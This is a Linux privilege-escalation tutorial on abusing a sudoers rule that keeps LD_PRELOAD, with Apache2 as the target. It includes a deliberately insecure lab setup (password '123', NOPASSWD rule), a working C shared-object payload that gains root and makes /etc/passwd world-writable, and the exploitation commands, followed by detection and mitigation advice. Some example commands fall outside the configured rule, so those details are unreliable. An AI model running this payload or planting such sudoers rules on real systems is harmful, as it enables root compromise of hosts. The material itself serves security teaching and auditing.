# LD_PRELOAD Privilege Escalation via Misconfigured sudo

The `LD_PRELOAD` environment variable can be abused to escalate privileges on a misconfigured sudo setup, specifically when users are permitted to retain `LD_PRELOAD` and run privileged binaries without a password prompt. This is a critical security issue that should be avoided when configuring sudo permissions.

## Core Concept

Allowing users to retain the `LD_PRELOAD` variable when running commands with sudo enables them to inject shared libraries to override functions in privileged binaries. This can permit arbitrary code execution as root, potentially resulting in privilege escalation or system compromise.

## Step-by-Step Explanation

This setup sequence installs Apache2 and sudo, creates a new user account, sets its password, and configures sudo permissions in `/etc/sudoers` with a dangerous environment retention setting.

### Install Apache2 and sudo

This updates package lists and installs the Apache2 web server and sudo utility:

```bash
apt update && apt install apache2 sudo
```

### Create a user named `site-admin` with a Bash shell

This command creates a new user, ensures a home directory is created (`-m`), and sets Bash as the default shell:

```bash
useradd -m site-admin -s /bin/bash
```


### Set the password for `site-admin`

This sets the password for the user to "123". This is insecure and should be replaced with a stronger password in production:

```bash
echo 'site-admin:123' | chpasswd
```


### Edit sudoers and add risky configurations

Edit the sudoers file:

```bash
vim /etc/sudoers
```

Then add the following lines:

```bash
Defaults        env_keep += "LD_PRELOAD"
site-admin ALL=(ALL) NOPASSWD: /usr/sbin/apache2
```

#### What this means

- By default, sudo **sanitizes** or removes environment variables like `LD_PRELOAD` for security reasons.
- Adding `LD_PRELOAD` to `env_keep` means users can pass this variable unchanged when executing commands via sudo.


## Explanation of the Payload

This code and commands illustrate a classic example of privilege escalation using `LD_PRELOAD` on a sudo configuration that improperly allows environment variable inheritance.

Create or edit the malicious shared object source file:

```bash
vim /tmp/env.c
```

Add the following C code:

```c
// evil.c - Simple privilege escalation payload
#include <stdio.h>
#include <stdlib.h>

void _init() {
    setuid(0);
    setgid(0);
    system("chmod 777 /etc/passwd");
}
```

- The `_init()` function is automatically called when the shared library is loaded by the dynamic linker.
- It sets the effective user ID and group ID to root (0).
- It then runs `chmod 777 /etc/passwd`, giving everyone full read/write/execute permissions on this sensitive system file.


### Compilation

Compile the exploit code into a shared object:

```bash
gcc -fPIC -shared -o /tmp/env.so /tmp/env.c -nostartfiles
```

- `-fPIC` produces position-independent code, needed for shared libraries.

- `-shared` creates a shared object (.so) file.

- `-nostartfiles` prevents automatic linking of startup files (optional here).


### Exploitation Commands

Run the privileged binary with `LD_PRELOAD` set to the malicious shared library:

```bash
sudo LD_PRELOAD=/tmp/env.so /usr/sbin/apache2
```

```bash
sudo LD_PRELOAD=/tmp/env.so apache2
```

```bash
sudo LD_PRELOAD=/tmp/env.so httpd
```
- Since `apache2` (or `httpd`, or any allowed binary) runs with root privileges via sudo and `LD_PRELOAD` is preserved, the dynamic linker loads the malicious library before the binary executes.

- The `_init()` function runs as root, escalating privileges and performing the malicious action.

- Even commands like `whoami` run this way will print "root", confirming arbitrary root command execution.

```bash
sudo LD_PRELOAD=/tmp/env.so whoami
```
## Summary

This technique exploits the combination of:

- **sudoers allowing `LD_PRELOAD` to be preserved** (via `Defaults env_keep += "LD_PRELOAD"`),
- **NOPASSWD execution of privileged binaries** (such as Apache),
- **Arbitrary shared library injection via `LD_PRELOAD`**.

It demonstrates why retaining `LD_PRELOAD` with sudo is a severe security risk and should always be disabled or removed for untrusted users.

## Security Implications

This demonstrates a common vulnerability in careless sudoers configuration. **Never allow untrusted users to retain `LD_PRELOAD` via `env_keep` in sudoers, especially with `NOPASSWD` rules.** Always sanitize the environment variables for privileged operations.

### Risky sudoers Configuration

| Configuration | Risk Level | Why It’s Dangerous |
| :-- | :-- | :-- |
| NOPASSWD with `env_keep += "LD_PRELOAD"` | Extremely High | Allows shared library injection as root |
| NOPASSWD without `env_keep`, with careful commands | Medium | Commands can still be abused |
| `env_keep` for safe variables (no `LD_PRELOAD`) | Low | Less likely to be exploited |

## Why Plain SUID Binaries Ignore `LD_PRELOAD`

A common misconception is that you can `LD_PRELOAD` a library directly into a **set-uid** root binary. You cannot. When a program runs with the set-uid or set-gid bit, the dynamic linker (`ld.so`) enters **secure-execution mode** and *ignores* `LD_PRELOAD`, `LD_LIBRARY_PATH`, and the other `LD_*` variables — precisely to stop this attack. So a bare `LD_PRELOAD=evil.so /path/to/suid-binary` is silently dropped.

That is why the realistic `LD_PRELOAD` privilege-escalation path is the **sudo `env_keep += "LD_PRELOAD"`** misconfiguration shown above: here it is *sudo* (not the SUID bit) that runs the target binary as root, and the explicitly-preserved variable survives into a normally-executed process, so the loader honours it.

| Scenario | Exploitable via `LD_PRELOAD`? |
| :-- | :-- |
| Plain SUID/SGID root binary | No — loader strips `LD_*` in secure-execution mode |
| `sudo` with `env_keep += "LD_PRELOAD"` | **Yes** — the vector documented here |
| Writable `/etc/ld.so.preload` or `ld.so.conf` entry | Yes, but that's a separate, more direct misconfiguration |

## Detection & Mitigation

- Audit sudo config: `sudo -l` (look for `env_keep` / `SETENV`) and `grep -ri ld_preload /etc/sudoers /etc/sudoers.d/`.
- Remove `LD_PRELOAD` / `LD_LIBRARY_PATH` from any `env_keep`; rely on sudo's default `env_reset`.
- Avoid `NOPASSWD` on binaries that load shared libraries; use minimal, specific command allow-lists.
- Monitor `/etc/ld.so.preload` and the sudoers files with file-integrity monitoring / `auditd`.
- Enumeration tools (LinPEAS, `sudo -l`) flag a kept `LD_PRELOAD` as a high-signal finding.

## Related

- [SUID Privilege Escalation](../Permissions-in-Linux/SUID-Privilege-Escalation/SUID-Privilege-Escalation.md)
- [Sudo Privilege Escalation](Sudo-Privilege-Escalation.md)
- [Linux Privilege Escalation](../README.md)
